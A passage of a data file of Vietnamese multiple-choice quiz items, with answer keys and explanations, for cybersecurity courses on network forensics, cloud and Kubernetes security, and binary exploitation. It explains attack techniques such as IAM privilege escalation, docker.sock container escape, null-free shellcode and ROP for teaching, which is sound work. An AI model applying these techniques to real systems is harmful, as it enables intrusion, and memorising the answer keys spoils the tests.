      explanation: "DAI kiểm tra tính hợp lệ của gói tin ARP đối chiếu với bảng liên kết IP-MAC tin cậy từ DHCP Snooping.",
    },
    {
      question: "Khi kẻ tấn công thực hiện MITM chặn lưu lượng HTTPS bằng chứng chỉ tự ký (Self-signed CA), trình duyệt của nạn nhân sẽ phản ứng thế nào?",
      options: [
        "Hiển thị cảnh báo bảo mật chứng chỉ không đáng tin cậy (Untrusted Certificate Authority)",
        "Tự động hạ cấp xuống HTTP mà không báo gì",
        "Bỏ qua xác thực và hiển thị ổ khóa xanh",
        "Tự động tắt card mạng",
      ],
      correct: 0,
      explanation: "Trình duyệt kiểm tra chuỗi tin cậy PKI; nếu CA ký không nằm trong Trust Store, cảnh báo lỗi chứng chỉ sẽ xuất hiện.",
    },
    {
      question: "Trong Wireshark, biểu hiện bất thường nào trong lưu lượng ARP gợi ý đang có cuộc tấn công ARP Spoofing?",
      options: [
        "Xuất hiện nhiều gói Gratuitous ARP hoặc một địa chỉ IP được ánh xạ tới hai địa chỉ MAC khác nhau (Duplicate IP address detected)",
        "Mỗi thiết bị chỉ gửi 1 gói ARP Request khi khởi động",
        "Lưu lượng DNS dùng cổng UDP 53",
        "Gói tin ICMP Ping có TTL = 64",
      ],
      correct: 0,
      explanation: "Wireshark thường cảnh báo 'Duplicate IP address configured' khi phát hiện hai MAC khác nhau cùng nhận sở hữu một IP.",
    },
  ],
  "mod-net301:s4": [
    {
      question: "Tại sao DNS Tunneling thường vượt qua được các tường lửa doanh nghiệp thông thường?",
      options: [
        "Vì hầu hết mạng nội bộ đều cho phép truy vấn DNS (UDP/53) đi ra ngoài để phân giải tên miền",
        "Vì DNS sử dụng cổng 22 SSH",
        "Vì DNS không đi qua card mạng",
        "Vì gói tin DNS có kích thước tối thiểu 10 MB",
      ],
      correct: 0,
      explanation: "DNS là dịch vụ hạ tầng thiết yếu nên hiếm khi bị chặn hoàn toàn, kẻ tấn công lợi dụng để giấu dữ liệu trong tên miền con (subdomain).",
    },
    {
      question: "Chỉ số thống kê nào giúp phát hiện hiệu quả các tên miền con được mã hóa dùng trong DNS Tunneling?",
      options: [
        "Độ dài subdomain bất thường và chỉ số Entropy (độ ngẫu nhiên ký tự) rất cao",
        "Tên miền chỉ có 3 ký tự như `abc.com`",
        "Bản ghi DNS chỉ truy vấn 1 lần mỗi tuần",
        "Thời gian TTL bằng 86400 giây",
      ],
      correct: 0,
      explanation: "Dữ liệu mã hóa Base32/Hex trong subdomain (ví dụ `a8f92c1e...evil.com`) có độ dài lớn và Shannon Entropy cao hơn nhiều so với tên miền tự nhiên.",
    },
    {
      question: "Loại bản ghi DNS (Record Type) nào thường bị lạm dụng để truyền tải dữ liệu nhị phân kích thước lớn từ C2 server về máy nạn nhân?",
      options: [
        "TXT và NULL records",
        "SOA record",
        "PTR record",
        "SRV record",
      ],
      correct: 0,
      explanation: "Bản ghi `TXT` và `NULL` cho phép chứa chuỗi văn bản hoặc dữ liệu mã hóa dài trong phần phản hồi DNS.",
    },
    {
      question: "Biện pháp kiến trúc mạng nào giúp kiểm soát và ngăn chặn DNS Tunneling hiệu quả nhất?",
      options: [
        "Bắt buộc mọi máy trạm đi qua DNS Resolver nội bộ (chặn UDP/53 trực tiếp ra Internet) kết hợp phân tích DNS logs / RPZ",
        "Đổi địa chỉ IP của tất cả máy chủ sang dải 10.0.0.0/8",
        "Tắt dịch vụ HTTP trên máy chủ web",
        "Chỉ dùng cáp mạng Cat6",
      ],
      correct: 0,
      explanation: "Ép toàn bộ truy vấn DNS qua resolver nội bộ có giám sát giúp phát hiện và chặn các tên miền C2 bất thường.",
    },
  ],
  "mod-net301:s5": [
    {
      question: "Khi điều tra tệp PCAP chứa dữ liệu bị rò rỉ qua HTTP, tùy chọn nào trong Wireshark cho phép trích xuất nhanh các tệp tin (ảnh, PDF, EXE, ZIP) đã truyền qua mạng?",
      options: [
        "File -> Export Objects -> HTTP",
        "Statistics -> Protocol Hierarchy",
        "Edit -> Preferences -> Appearance",
        "Capture -> Interfaces",
      ],
      correct: 0,
      explanation: "Tính năng `Export Objects -> HTTP` tự động tái tạo các đối tượng/tệp tin đã được truyền trong phiên HTTP.",
    },
    {
      question: "Để giải mã lưu lượng TLS 1.3 trong Wireshark khi phục vụ điều tra pháp chứng hợp pháp trên máy thử nghiệm, ta cần tệp nào?",
      options: [
        "SSLKEYLOGFILE (chứa session keys do trình duyệt/ứng dụng xuất ra)",
        "Tệp `/etc/passwd`",
        "Khóa công khai của Root CA",
        "Địa chỉ MAC của router",
      ],
      correct: 0,
      explanation: "Do TLS 1.3 dùng Ephemeral Diffie-Hellman (PFS), không thể giải mã chỉ bằng private key server mà phải dùng `SSLKEYLOGFILE`.",
    },
    {
      question: "Khi sử dụng công cụ dòng lệnh `tshark` để trích xuất nhanh danh sách các tên miền được truy vấn từ tệp `capture.pcap`, tham số nào phù hợp?",
      options: [
        "`tshark -r capture.pcap -Y \"dns.flags.response == 0\" -T fields -e dns.qry.name`",
        "`tshark -i eth0 -w output.txt`",
        "`tshark -D`",
        "`tshark -v`",
      ],
      correct: 0,
      explanation: "Cờ `-Y` lọc bản tin truy vấn DNS (`response == 0`) và `-T fields -e dns.qry.name` in ra tên miền được hỏi.",
    },
    {
      question: "Trong quá trình Network Forensics, tại sao cần tính và lưu trữ giá trị băm SHA-256 của tệp PCAP gốc ngay khi thu thập?",
      options: [
        "Đảm bảo tính toàn vẹn bằng chứng (Chain of Custody), chứng minh tệp không bị chỉnh sửa trong quá trình phân tích",
        "Nén dung lượng tệp PCAP xuống còn 10%",
        "Tự động giải mã các gói tin bị mã hóa",
        "Chuyển đổi tệp PCAP sang định dạng JSON",
      ],
      correct: 0,
      explanation: "Giá trị băm SHA-256 là tiêu chuẩn pháp chứng số để xác thực tính nguyên vẹn của bằng chứng.",
    },
  ],
  "mod-cld401:s1": [
    {
      question: "Trong Mô hình Trách nhiệm Chung (Shared Responsibility Model) của AWS đối với dịch vụ IaaS (EC2), trách nhiệm bảo vệ dữ liệu khách hàng, cấu hình IAM và vá hệ điều hành khách (Guest OS) thuộc về ai?",
      options: [
        "Hoàn toàn thuộc về AWS",
        "Thuộc về Khách hàng (Security IN the Cloud)",
        "Thuộc về nhà cung cấp ISP",
        "Không ai chịu trách nhiệm",
      ],
      correct: 1,
      explanation: "AWS bảo vệ hạ tầng vật lý và lớp ảo hóa (Security OF the Cloud), còn khách hàng chịu trách nhiệm cấu hình IAM, OS, ứng dụng và dữ liệu (Security IN the Cloud).",
    },
    {
      question: "Theo logic đánh giá chính sách (Policy Evaluation Logic) trong AWS IAM, nếu một hành động vừa có `Allow` ở Identity Policy vừa có `Explicit Deny` ở SCP hoặc Resource Policy thì kết quả là gì?",
      options: [
        "Được phép (Allow)",
        "Bị từ chối (Explicit Deny luôn thắng mọi Allow)",
        "Chờ quản trị viên xác nhận qua email",
        "Chỉ cho phép đọc dữ liệu",
      ],
      correct: 1,
      explanation: "Trong AWS IAM, một `Explicit Deny` ở bất kỳ tầng policy nào luôn ghi đè và từ chối yêu cầu bất kể có bao nhiêu `Allow`.",
    },
    {
      question: "Nguyên tắc 'Least Privilege' khi viết AWS IAM Policy có nghĩa là gì?",
      options: [
        "Gán quyền `AdministratorAccess` cho mọi dịch vụ để tránh lỗi",
        "Chỉ cấp đúng các quyền (`Action`), trên đúng tài nguyên (`Resource`) và điều kiện (`Condition`) tối thiểu cần thiết cho công việc",
        "Cho phép mọi người dùng dùng chung một Access Key",
        "Xóa toàn bộ IAM Roles",
      ],
      correct: 1,
      explanation: "Least Privilege giới hạn bán kính ảnh hưởng (blast radius) nếu một credential hoặc workload bị xâm nhập.",
    },
    {
      question: "Service Control Policies (SCPs) trong AWS Organizations dùng để làm gì?",
      options: [
        "Đặt ranh giới quyền tối đa (Guardrails) cho các tài khoản thành viên trong Organization",
        "Tự động cấp phát địa chỉ IP công cộng",
        "Thay thế Security Group của EC2",
        "Tăng tốc độ đọc ghi S3",
      ],
      correct: 0,
      explanation: "SCP giới hạn các hành động tối đa mà người dùng/role (kể cả Root user của tài khoản thành viên) có thể thực hiện.",
    },
  ],
  "mod-cld401:s2": [
    {
      question: "Sự kết hợp quyền nào trong AWS IAM thường cho phép kẻ tấn công leo thang đặc quyền bằng cách gắn một Role có quyền cao hơn vào tài nguyên mới (như EC2 hoặc Lambda)?",
      options: [
        "`iam:PassRole` kết hợp với quyền tạo tài nguyên (`ec2:RunInstances` hoặc `lambda:CreateFunction`)",
        "`s3:GetObject` và `s3:ListBucket`",
        "`cloudwatch:GetMetricData`",
        "`ec2:DescribeInstances`",
      ],
      correct: 0,
      explanation: "Nếu user có `iam:PassRole` trên một role đặc quyền cao và quyền khởi tạo EC2/Lambda, họ có thể gắn role đó vào instance/function mình kiểm soát để thực thi lệnh với quyền của role đó.",
    },
    {
      question: "Quyền `iam:CreatePolicyVersion` hoặc `iam:SetDefaultPolicyVersion` nguy hiểm như thế nào nếu bị cấp quá rộng?",
      options: [
        "Kẻ tấn công có thể tạo phiên bản policy mới chứa `Action: *, Resource: *` và đặt làm mặc định để chiếm quyền Admin",
        "Chỉ cho phép đổi tên hiển thị của user",
        "Chỉ dùng để xem lịch sử đăng nhập",
        "Tự động khóa tài khoản root",
      ],
      correct: 0,
      explanation: "Quyền chỉnh sửa phiên bản policy cho phép tự cấp thêm toàn quyền quản trị nếu không bị giới hạn tài nguyên.",
    },
    {
      question: "Làm thế nào để ngăn chặn kịch bản user tự tạo IAM Role mới có quyền `AdministratorAccess`?",
      options: [
        "Áp dụng IAM Permissions Boundary giới hạn tập quyền tối đa mà các role/user mới tạo có thể sở hữu",
        "Tắt dịch vụ CloudTrail",
        "Chỉ sử dụng mật khẩu 8 ký tự",
        "Xóa hết Security Groups",
      ],
      correct: 0,
      explanation: "Permissions Boundary đóng vai trò trần quyền hạn tối đa, ngăn chặn việc tạo thực thể mới có quyền vượt quá giới hạn cho phép.",
    },
    {
      question: "Công cụ nào của AWS ghi lại toàn bộ lịch sử gọi API IAM (như `AssumeRole`, `CreateAccessKey`, `AttachUserPolicy`) phục vụ điều tra leo thang đặc quyền?",
      options: [
        "AWS CloudTrail",
        "AWS Route 53",
        "AWS CloudFront",
        "AWS Snowball",
      ],
      correct: 0,
      explanation: "AWS CloudTrail ghi nhận chi tiết mọi lời gọi API quản trị và dữ liệu kèm danh tính người gọi, IP nguồn và thời gian.",
    },
  ],
  "mod-cld401:s3": [
    {
      question: "Cài đặt nào trên AWS S3 giúp chặn toàn bộ việc cấu hình công khai (Public Access) thông qua cả ACL lẫn Bucket Policy ở cấp độ tài khoản hoặc bucket?",
      options: [
        "S3 Block Public Access",
        "S3 Transfer Acceleration",
        "S3 Requester Pays",
        "S3 Static Website Hosting",
      ],
      correct: 0,
      explanation: "S3 Block Public Access là lớp bảo vệ cưỡng bức ngăn chặn vô tình mở public bucket qua ACL hoặc Policy.",
    },
    {
      question: "Sự khác biệt chính giữa mã hóa `SSE-S3` và `SSE-KMS` khi bảo vệ dữ liệu trên S3 là gì?",
      options: [
        "SSE-KMS cho phép kiểm soát quyền truy cập khóa KMS riêng biệt, xoay khóa theo lịch và ghi log sử dụng khóa trong CloudTrail",
        "SSE-S3 dùng thuật toán MD5 còn SSE-KMS không mã hóa",
        "SSE-KMS chỉ dùng cho file dưới 1 KB",
        "SSE-S3 cho phép tải file không cần xác thực",
      ],
      correct: 0,
      explanation: "Với SSE-KMS, người đọc object S3 phải có cả quyền đọc S3 lẫn quyền `kms:Decrypt` trên khóa KMS tương ứng.",
    },
    {
      question: "Lỗi cấu hình nào trên S3 Bucket Policy cho phép bất kỳ tài khoản AWS nào trên Internet cũng có thể đọc dữ liệu?",
      options: [
        "Đặt `Principal: \"*\"` mà không có điều kiện (`Condition`) giới hạn VPC, IP hoặc Account ID",
        "Bật S3 Versioning",
        "Bật Server Access Logging",
        "Yêu cầu `aws:SecureTransport: true`",
      ],
      correct: 0,
      explanation: "`Principal: \"*\"` kết hợp `Effect: \"Allow\"` không kèm điều kiện mở quyền truy cập cho toàn bộ Internet.",
    },
    {
      question: "Điều kiện `\"Bool\": { \"aws:SecureTransport\": \"false\" }` với `Effect: \"Deny\"` trong S3 Bucket Policy có tác dụng gì?",
      options: [
        "Từ chối mọi kết nối HTTP không mã hóa, ép buộc truy cập S3 qua HTTPS/TLS",
        "Chặn toàn bộ kết nối từ trình duyệt web",
        "Tự động xóa bucket sau 30 ngày",
        "Cho phép tải xuống ẩn danh",
      ],
      correct: 0,
      explanation: "Policy này từ chối mọi request khi `aws:SecureTransport` là `false`, đảm bảo dữ liệu truyền tải luôn được mã hóa TLS.",
    },
  ],
  "mod-cld401:s4": [
    {
      question: "Trong Kubernetes RBAC, sự khác biệt giữa `Role` và `ClusterRole` là gì?",
      options: [
        "`Role` giới hạn phạm vi trong một Namespace cụ thể; `ClusterRole` áp dụng trên toàn bộ Cluster (bao gồm cả tài nguyên cấp cluster)",
        "`Role` chỉ dùng cho Pod Windows",
        "`ClusterRole` không thể gắn với ServiceAccount",
        "Hai đối tượng này hoàn toàn giống nhau",
      ],
      correct: 0,
      explanation: "`Role` + `RoleBinding` phân quyền theo Namespace, còn `ClusterRole` + `ClusterRoleBinding` phân quyền toàn Cluster.",
    },
    {
      question: "Chuẩn Pod Security Standards (PSS) mức `Restricted` yêu cầu cấu hình nào cho container?",
      options: [
        "Chạy với user non-root (`runAsNonRoot: true`), không leo thang đặc quyền (`allowPrivilegeEscalation: false`) và drop `ALL` capabilities",
        "Bắt buộc chạy ở chế độ `privileged: true`",
        "Chia sẻ mạng trực tiếp với node (`hostNetwork: true`)",
        "Mount thư mục `/` của host vào container",
      ],
      correct: 0,
      explanation: "Mức `Restricted` áp dụng các thực hành hardening nghiêm ngặt nhất để ngăn container breakout.",
    },
    {
      question: "Tại sao nên đặt `automountServiceAccountToken: false` cho các Pod không cần giao tiếp với Kubernetes API Server?",
      options: [
        "Tránh để lộ JWT ServiceAccount token bên trong `/var/run/secrets/kubernetes.io/serviceaccount/token` nếu Pod bị RCE",
        "Giúp Pod khởi động nhanh hơn 10 lần",
        "Tự động mã hóa ổ đĩa của Node",
        "Bật tính năng tự động mở rộng Pod",
      ],
      correct: 0,
      explanation: "Nếu Pod bị xâm nhập và không cần gọi K8s API, việc không mount token ngăn kẻ tấn công lấy token để thăm dò cluster.",
    },
    {
      question: "Mục đích của `NetworkPolicy` trong Kubernetes là gì?",
      options: [
        "Kiểm soát lưu lượng mạng Ingress/Egress giữa các Pod dựa trên Label, Namespace và IP block (Micro-segmentation)",
        "Phân chia dung lượng RAM cho từng Pod",
        "Lưu trữ mật khẩu cơ sở dữ liệu",
        "Quản lý phiên bản Docker Image",
      ],
      correct: 0,
      explanation: "NetworkPolicy hoạt động như tường lửa tầng L3/L4 giữa các Pod nhằm hạn chế di chuyển ngang trong cluster.",
    },
  ],
  "mod-cld401:s5": [
    {
      question: "Tại sao việc mount `/var/run/docker.sock` vào bên trong một container lại cực kỳ nguy hiểm?",
      options: [
        "Bất kỳ ai chiếm được container đó có thể gửi lệnh tới Docker Daemon trên host để tạo một container `privileged` mới mount toàn bộ `/` của máy chủ host",
        "Làm chậm tốc độ ghi log của container",
        "Khiến container không kết nối được DNS",
        "Chỉ ảnh hưởng đến múi giờ của container",
      ],
      correct: 0,
      explanation: "Quyền truy cập `docker.sock` tương đương toàn quyền root trên máy chủ host thông qua việc khởi chạy container đặc quyền.",
    },
    {
      question: "Cờ `privileged: true` trên container cho phép điều gì xảy ra?",
      options: [
        "Container nhận gần như toàn bộ Linux capabilities và quyền truy cập trực tiếp các thiết bị (`/dev`) của host, dễ dàng thoát khỏi cô lập",
        "Container được ưu tiên băng thông mạng hơn",
        "Container tự động bật mã hóa TLS",
        "Container chỉ đọc được biến môi trường của chính nó",
      ],
      correct: 0,
      explanation: "Chế độ privileged vô hiệu hóa hầu hết các lớp cô lập namespace/cgroups/capabilities, cho phép mount ổ đĩa host hoặc nạp kernel module.",
    },
    {
      question: "Linux Capability `CAP_SYS_ADMIN` thường được ví như quyền gì trong môi trường container?",
      options: [
        "Gần tương đương với quyền `root` toàn diện vì cho phép thực hiện hàng loạt thao tác hệ thống nhạy cảm như `mount`, `bpf`, `setns`",
        "Chỉ cho phép đổi tên file trong `/tmp`",
        "Chỉ cho phép mở cổng mạng dưới 1024",
        "Chỉ cho phép xem danh sách tiến trình của chính user đó",
      ],
      correct: 0,
      explanation: "`CAP_SYS_ADMIN` quá rộng và thường bị lạm dụng để thoát khỏi container (ví dụ kỹ thuật `release_agent` cgroups).",
    },
    {
      question: "Lớp bảo vệ nhân Linux nào giới hạn danh sách các System Call (syscalls) mà một container được phép gọi?",
      options: [
        "Seccomp (Secure Computing Mode)",
        "DNSSEC",
        "BGP",
        "SNMP",
      ],
      correct: 0,
      explanation: "Seccomp profile (như `RuntimeDefault`) chặn các syscall nguy hiểm không cần thiết như `kexec_load`, `ptrace` hoặc `unshare`.",
    },
  ],
  "mod-cld401:s6": [
    {
      question: "Trong kịch bản Cloud Kill Chain từ EC2 bị SSRF lên AWS Org Root, bước đầu tiên kẻ tấn công thường làm sau khi lấy được IAM Role credentials tạm thời từ IMDS là gì?",
      options: [
        "Gọi `aws sts get-caller-identity` và liệt kê quyền hạn hiện có của Role để tìm đường leo thang hoặc truy cập S3/Secrets Manager",
        "Xóa toàn bộ VPC ngay lập tức",
        "Cài đặt trình duyệt Chrome trên EC2",
        "Đổi tên miền công ty trên Route 53",
      ],
      correct: 0,
      explanation: "`sts:GetCallerIdentity` xác nhận danh tính role bị đánh cắp, sau đó kẻ tấn công trinh sát quyền hạn để tìm bước pivot tiếp theo.",
    },
    {
      question: "Cấu hình AWS IMDSv2 yêu cầu `HttpPutResponseHopLimit: 1` nhằm mục đích gì cho các workload chạy container trên EC2?",
      options: [
        "Ngăn các container chạy phía sau lớp NAT/bridge (tăng hop TTL) lấy được metadata token của EC2 host",
        "Cho phép mọi container truy cập không giới hạn vào IMDS",
        "Tăng tốc độ phản hồi IMDS lên 1ms",
        "Tắt hoàn toàn card mạng của EC2",
      ],
      correct: 0,
      explanation: "Giới hạn hop limit = 1 khiến gói phản hồi PUT token bị drop nếu đi qua cầu nối mạng container.",
    },
    {
      question: "Dịch vụ nào của AWS chuyên dùng để phát hiện tự động các hành vi bất thường như sử dụng IAM credentials của EC2 từ một địa chỉ IP bên ngoài AWS?",
      options: [
        "Amazon GuardDuty",
        "AWS Elastic Beanstalk",
        "Amazon Polly",
        "AWS Glacier",
      ],
      correct: 0,
      explanation: "Amazon GuardDuty phân tích CloudTrail, VPC Flow Logs và DNS logs để phát hiện các mẫu tấn công như `UnauthorizedAccess:IAMUser/InstanceCredentialExfiltration`.",
    },
    {
      question: "Để ngăn chặn tài khoản AWS bị chiếm quyền leo thang lên cấp Organization, tài khoản Management (Root Org) nên được thiết kế như thế nào?",
      options: [
        "Không chạy bất kỳ workload ứng dụng nào trên tài khoản Management, bật MFA phần cứng cho Root và cô lập truy cập nghiêm ngặt",
        "Chạy toàn bộ máy chủ web công khai trên tài khoản Management cho tiện",
        "Tắt CloudTrail trên tài khoản Management",
        "Chia sẻ Access Key của tài khoản Management cho mọi lập trình viên",
      ],
      correct: 0,
      explanation: "Tài khoản Management của AWS Organization chỉ nên dùng cho quản trị thanh toán và SCP, tuyệt đối không chứa workload.",
    },
  ],
  "mod-rev501:s1": [
    {
      question: "Theo quy ước gọi hàm System V AMD64 ABI (Linux x86_64), 6 tham số nguyên đầu tiên được truyền vào hàm qua các thanh ghi nào theo đúng thứ tự?",
      options: [
        "RDI, RSI, RDX, RCX, R8, R9",
        "EAX, EBX, ECX, EDX, ESI, EDI",
        "RAX, RBX, RSP, RBP, RIP, R15",
        "R10, R11, R12, R13, R14, R15",
      ],
      correct: 0,
      explanation: "System V AMD64 ABI quy định 6 thanh ghi truyền tham số lần lượt là RDI, RSI, RDX, RCX, R8, R9; các tham số tiếp theo đẩy lên Stack.",
    },
    {
      question: "Thanh ghi nào trong kiến trúc x86_64 luôn trỏ tới địa chỉ của lệnh tiếp theo sẽ được CPU thực thi?",
      options: [
        "RIP (Instruction Pointer)",
        "RSP (Stack Pointer)",
        "RBP (Base Pointer)",
        "RAX (Accumulator)",
      ],
      correct: 0,
      explanation: "RIP (Instruction Pointer) điều khiển luồng thực thi; mục tiêu của nhiều kỹ thuật khai thác nhị phân là chiếm quyền kiểm soát giá trị RIP.",
    },
    {
      question: "Trong kiến trúc x86_64 trên Linux, ngăn xếp (Stack) phát triển theo chiều nào khi thực hiện lệnh `PUSH`?",
      options: [
        "Từ địa chỉ bộ nhớ cao xuống địa chỉ bộ nhớ thấp (giảm giá trị RSP)",
        "Từ địa chỉ thấp lên địa chỉ cao",
        "Ngẫu nhiên tùy thuộc vào ASLR",
        "Chỉ tăng lên khi gọi `malloc()`",
      ],
      correct: 0,
      explanation: "Stack phát triển xuống vùng địa chỉ thấp hơn (RSP giảm đi 8 byte mỗi lần PUSH 64-bit), trong khi buffer được ghi từ địa chỉ thấp lên cao.",
    },
    {
      question: "Lệnh `CALL func` trên x86_64 thực hiện đồng thời hai thao tác nào?",
      options: [
        "Đẩy địa chỉ trả về (Return Address - lệnh ngay sau CALL) lên Stack và nhảy RIP tới địa chỉ của `func`",
        "Xóa toàn bộ thanh ghi về 0",
        "Cấp phát vùng nhớ trên Heap",
        "Giải phóng toàn bộ Stack Frame hiện tại",
      ],
      correct: 0,
      explanation: "`CALL` lưu Return Address lên đỉnh Stack để lệnh `RET` sau này biết quay về đâu.",
    },
  ],
  "mod-rev501:s2": [
    {
      question: "Chức năng nổi bật của Decompiler trong NSA Ghidra giúp ích gì nhất cho nhà phân tích dịch ngược?",
      options: [
        "Chuyển đổi mã máy/assembly thành mã giả C (Pseudo-C) dễ đọc để phân tích logic và tìm lỗ hổng nhanh hơn",
        "Tự động biên dịch lại mã nguồn thành Python",
        "Quét lỗ hổng SQL Injection trên website",
        "Tạo chứng chỉ SSL tự động",
      ],
      correct: 0,
      explanation: "Ghidra Decompiler tái cấu trúc biến cục bộ, vòng lặp và nhánh điều kiện từ hợp ngữ sang mã giả C.",
    },
    {
      question: "Tính năng Cross-References (XREFs) trong Ghidra dùng để làm gì?",
      options: [
        "Tìm tất cả các vị trí trong mã nhị phân có gọi tới một hàm hoặc tham chiếu tới một chuỗi/biến cụ thể",
        "Mã hóa tệp thực thi ELF",
        "Thay đổi địa chỉ MAC của máy tính",
        "Tăng tốc độ chạy của file nhị phân",
      ],
      correct: 0,
      explanation: "XREFs giúp lần ngược từ một chuỗi thông báo hoặc hàm nguy hiểm (như `strcpy`) về các hàm đã gọi nó.",
    },
    {
      question: "Trong tệp thực thi ELF trên Linux, bảng `PLT` (Procedure Linkage Table) và `GOT` (Global Offset Table) phục vụ cơ chế nào?",
      options: [
        "Liên kết động (Dynamic Linking) để gọi các hàm trong thư viện chia sẻ (như `libc`) tại thời điểm chạy",
        "Lưu trữ ảnh biểu tượng của chương trình",
        "Nén dữ liệu trong phân đoạn `.rodata`",
        "Kiểm tra chữ ký số của trình duyệt",
      ],
      correct: 0,
      explanation: "PLT/GOT giúp giải quyết địa chỉ thực của các hàm thư viện ngoài (`printf`, `system`) khi nạp chương trình.",
    },
    {
      question: "Khi phân tích tĩnh bằng lệnh `file` và `checksec` trên một binary Linux, thông tin nào cho biết binary có được bảo vệ chống ghi đè Return Address hay không?",
      options: [
        "Stack Canary (Stack Protector)",
        "Định dạng UTF-8",
        "Tên tác giả trong comment",
        "Ngày biên dịch file",
      ],
      correct: 0,
      explanation: "Stack Canary chèn một giá trị ngẫu nhiên trước Saved RBP/Return Address và kiểm tra lại trước khi hàm `RET`.",
    },
  ],
  "mod-rev501:s3": [
    {
      question: "Tại sao hàm `gets()` và `strcpy()` trong ngôn ngữ C lại cực kỳ dễ gây ra lỗi tràn bộ đệm ngăn xếp (Stack Buffer Overflow)?",
      options: [
        "Vì chúng sao chép dữ liệu cho tới khi gặp byte NULL (`\\x00`) hoặc xuống dòng mà không kiểm tra kích thước tối đa của buffer đích",
        "Vì chúng chỉ hoạt động trên bộ vi xử lý 32-bit",
        "Vì chúng tự động giải phóng con trỏ ngay sau khi gọi",
        "Vì chúng mã hóa dữ liệu trước khi ghi",
      ],
      correct: 0,
      explanation: "`gets()` và `strcpy()` thiếu tham số giới hạn độ dài, cho phép dữ liệu ghi tràn qua Saved RBP và Return Address.",
    },
    {
      question: "Cơ chế bảo vệ 'Stack Canary' phát hiện hành vi tràn bộ đệm vào thời điểm nào?",
      options: [
        "Ngay trước khi hàm kết thúc (`RET`), chương trình so sánh giá trị Canary trên stack với giá trị chuẩn; nếu khác nhau sẽ gọi `__stack_chk_fail` và dừng ngay",
        "Trước khi người dùng nhập dữ liệu",
        "Sau khi máy tính khởi động lại",
        "Chỉ kiểm tra khi gọi hàm `printf`",
      ],
      correct: 0,
      explanation: "Vì buffer tràn tuần tự từ dưới lên Return Address, kẻ tấn công bắt buộc phải ghi đè qua Canary, từ đó bị phát hiện trước khi `RET`.",
    },
    {
      question: "Giá trị 'Offset' trong khai thác Stack Buffer Overflow là khoảng cách tính từ đâu đến đâu?",
      options: [
        "Từ địa chỉ bắt đầu của buffer nhập liệu đến vị trí lưu Return Address trên Stack",
        "Từ phân đoạn `.text` đến ổ cứng",
        "Từ cổng mạng 80 đến cổng 443",
        "Từ đầu file ELF đến cuối file",
      ],
      correct: 0,
      explanation: "Xác định chính xác Offset (bằng pattern cyclic hoặc tính trong debugger) giúp đặt địa chỉ nhảy đè đúng vào vị trí Return Address.",
    },
    {
      question: "Hàm thay thế an toàn hơn trong thư viện chuẩn C để đọc chuỗi từ `stdin` có giới hạn kích thước là gì?",
      options: [
        "`fgets(buffer, sizeof(buffer), stdin)`",
        "`gets(buffer)`",
        "`scanf(\"%s\", buffer)`",
        "`sprintf(buffer, \"%s\", input)`",
      ],
      correct: 0,
      explanation: "`fgets()` nhận tham số kích thước tối đa `sizeof(buffer)` và luôn đảm bảo kết thúc bằng byte NULL an toàn.",
    },
  ],
  "mod-rev501:s4": [
    {
      question: "Tại sao khi viết Shellcode để khai thác các hàm thao tác chuỗi trong C (như `strcpy`), lập trình viên khai thác phải loại bỏ hoàn toàn byte `0x00` (Null Byte)?",
      options: [
        "Vì `strcpy` coi `0x00` là ký tự kết thúc chuỗi (`\\0`) và sẽ ngừng sao chép phần shellcode phía sau",
        "Vì CPU x86_64 không thể thực thi lệnh nào chứa số 0",
        "Vì hệ điều hành Linux cấm mọi tệp có byte `0x00`",
        "Vì byte `0x00` làm tăng dung lượng RAM gấp đôi",
      ],
      correct: 0,
      explanation: "Các hàm chuỗi C dừng copy ngay khi gặp byte NULL, làm shellcode bị cắt cụt giữa chừng.",
    },
    {
      question: "Kỹ thuật hợp ngữ phổ biến nào giúp đặt giá trị `0` vào thanh ghi `RAX` mà không tạo ra byte `0x00` trong mã máy?",
      options: [
        "`xor rax, rax`",
        "`mov rax, 0x0000000000000000`",
        "`add rax, 0`",
        "`nop`",
      ],
      correct: 0,
      explanation: "Lệnh `xor rax, rax` xóa thanh ghi về 0 chỉ với mã máy ngắn gọn (`48 31 c0`), hoàn toàn không chứa byte NULL.",
    },
    {
      question: "Trong Linux x86_64, lệnh nào dùng để kích hoạt System Call (ví dụ gọi `execve(\"/bin/sh\", 0, 0)` với `rax = 59`)?",
      options: [
        "`syscall`",
        "`int 0x80` (chuẩn cũ 32-bit)",
        "`ret`",
        "`hlt`",
      ],
      correct: 0,
      explanation: "Kiến trúc x86_64 sử dụng lệnh `syscall` với số hiệu syscall đặt trong `RAX` (59 là `sys_execve`).",
    },
    {
      question: "Cơ chế bảo vệ bộ nhớ `NX` (No-Execute / DEP) ngăn chặn shellcode chạy trên Stack bằng cách nào?",
      options: [
        "Đánh dấu các vùng nhớ dữ liệu (Stack, Heap) không có quyền thực thi (`X`); CPU sẽ sinh lỗi Segmentation Fault nếu RIP nhảy vào đó",
        "Mã hóa toàn bộ Stack bằng AES",
        "Xóa lệnh `syscall` khỏi nhân Linux",
        "Giới hạn kích thước chương trình tối đa 1 MB",
      ],
      correct: 0,
      explanation: "NX/DEP tách biệt quyền Ghi (Write) và quyền Thực thi (Execute) (W^X), vô hiệu hóa việc chạy shellcode trực tiếp trên Stack.",
    },
  ],
  "mod-rev501:s5": [
    {
      question: "Kỹ thuật Return-Oriented Programming (ROP) vượt qua cơ chế bảo vệ NX/DEP bằng cách nào?",
      options: [
        "Xâu chuỗi các đoạn mã hợp ngữ ngắn có sẵn kết thúc bằng `ret` (gọi là Gadgets) trong vùng nhớ thực thi của chương trình/thư viện",
        "Tắt bit NX trong BIOS từ xa",
        "Chèn shellcode trực tiếp vào biến môi trường và nhảy vào đó",
        "Dùng trình duyệt web để biên dịch lại file ELF",
      ],
      correct: 0,
      explanation: "ROP không cần chèn mã mới; nó tái sử dụng các đoạn lệnh hợp lệ kết thúc bằng `ret` đã nằm sẵn trong phân đoạn `.text`.",
    },
    {
      question: "Cơ chế ASLR (Address Space Layout Randomization) gây khó khăn gì cho việc xây dựng chuỗi ROP?",
      options: [
        "Ngẫu nhiên hóa địa chỉ nền của Stack, Heap và các thư viện chia sẻ (`libc`) mỗi lần chương trình khởi chạy",
        "Xóa toàn bộ hàm `system()` khỏi `libc`",
        "Làm CPU chạy chậm hơn 50%",
        "Chặn toàn bộ kết nối mạng",
      ],
      correct: 0,
      explanation: "Do địa chỉ `libc` thay đổi mỗi lần chạy, kẻ tấn công không thể hardcode địa chỉ gadget mà cần thêm lỗi rò rỉ địa chỉ (Info Leak).",
    },
    {
      question: "Trong x86_64, gadget `pop rdi; ret` thường được dùng trong chuỗi ROP để làm gì?",
      options: [
